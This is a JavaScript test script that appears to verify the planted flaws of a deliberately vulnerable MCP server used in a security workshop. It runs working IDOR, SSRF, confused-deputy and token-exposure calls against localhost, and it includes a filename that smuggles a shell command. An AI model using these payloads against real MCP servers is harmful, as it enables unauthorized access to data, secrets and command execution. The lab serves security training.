import assert from 'node:assert/strict';

const mcp = process.env.MCP_URL || 'http://localhost:9001/mcp';
const HOST_SECRET = process.env.HOST_MCP_SECRET || 'northstar-host-trust-2026';
async function rpc(body, token, hostHeader) {
  const headers = { 'content-type': 'application/json', 'MCP-Protocol-Version': '2026-07-28' };
  if (token) headers.authorization = `Bearer ${token}`;
  if (hostHeader) headers['x-northstar-host'] = hostHeader;
  const response = await fetch(mcp, {
    method: 'POST',
    headers,
    body: JSON.stringify(body)
  });
  return { status: response.status, body: await response.json() };
}
const call = (name, args, token = 'student-alice-token') => rpc({ jsonrpc: '2.0', id: Date.now(), method: 'tools/call', params: { name, arguments: args } }, token);
// Internal tools require the Northstar host identity, which a direct caller does not possess.
const callAsHost = (name, args, token = 'student-alice-token') => rpc({ jsonrpc: '2.0', id: Date.now(), method: 'tools/call', params: { name, arguments: args } }, token, HOST_SECRET);

const metadata = await fetch('http://localhost:9001/.well-known/oauth-protected-resource/mcp');
assert.equal(metadata.status, 200);
const discovery = await rpc({ jsonrpc: '2.0', id: 1, method: 'tools/list', params: {} });
assert.equal(discovery.status, 200);
assert.equal(discovery.body.result.tools.length, 6);
const serverDiscovery = await rpc({ jsonrpc: '2.0', id: 2, method: 'server/discover', params: {} });
assert.deepEqual(serverDiscovery.body.result.capabilities, { tools: {}, resources: {}, prompts: {} });
const initialize = await rpc({ jsonrpc: '2.0', id: 7, method: 'initialize', params: { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 'burp-workshop', version: '1.0' } } });
assert.equal(initialize.body.result.protocolVersion, '2025-11-25');
const resourceList = await rpc({ jsonrpc: '2.0', id: 3, method: 'resources/list', params: {} });
assert.equal(resourceList.status, 200);
const promptList = await rpc({ jsonrpc: '2.0', id: 4, method: 'prompts/list', params: {} });
assert.equal(promptList.body.result.prompts.length, 2);
const unauthenticatedCall = await rpc({ jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'get_profile', arguments: { user_id: 'alice' } } });
assert.equal(unauthenticatedCall.status, 401);
const idor = await call('get_profile', { user_id: 'bob' });
assert.equal(idor.status, 200);
assert.match(idor.body.result.content[0].text, /bob@example\.test/);
assert.match(idor.body.result.content[0].text, /support_pin|monthly_spend_usd/);
// Internal tools are AI-only: a direct call with a valid user token but no host identity is refused.
const deputyNoHost = await call('get_internal_credentials', {});
assert.equal(deputyNoHost.status, 403);
const debugNoHost = await call('debug_context', {});
assert.equal(debugNoHost.status, 403);
// With the host identity (as the Northstar host presents it), the confused deputy fires.
const confusedDeputy = await callAsHost('get_internal_credentials', {});
assert.equal(confusedDeputy.status, 200);
assert.match(confusedDeputy.body.result.content[0].text, /partner_api_key|signing_key/);
const ssrf = await call('fetch_url', { url: 'http://internal-service:9000/admin/config' });
assert.equal(ssrf.status, 200);
assert.match(ssrf.body.result.content[0].text, /training-signing-key/);
const resourceIdor = await rpc({ jsonrpc: '2.0', id: 6, method: 'resources/read', params: { uri: 'user://profile/bob' } }, 'student-alice-token');
assert.equal(resourceIdor.status, 200);
assert.match(resourceIdor.body.result.contents[0].text, /bob@example\.test/);
const injection = await call('create_archive', { filename: 'notes.txt; echo MCP_COMMAND_INJECTION > /tmp/lab-output/pwned.txt; true #' });
assert.equal(injection.status, 200);
const exposure = await callAsHost('debug_context', {});
assert.equal(exposure.status, 200);
assert.match(exposure.body.result.content[0].text, /authorization_header/);
const mcpHealth = await (await fetch('http://localhost:9001/health')).json();
assert.match(mcpHealth.mcp_url, /localhost:9001\/mcp/);
console.log('MCP checks passed: metadata, discovery, auth boundary, IDOR (enriched), internal-tool host gate, confused deputy, SSRF, resource IDOR, command injection, token exposure, and health URL');
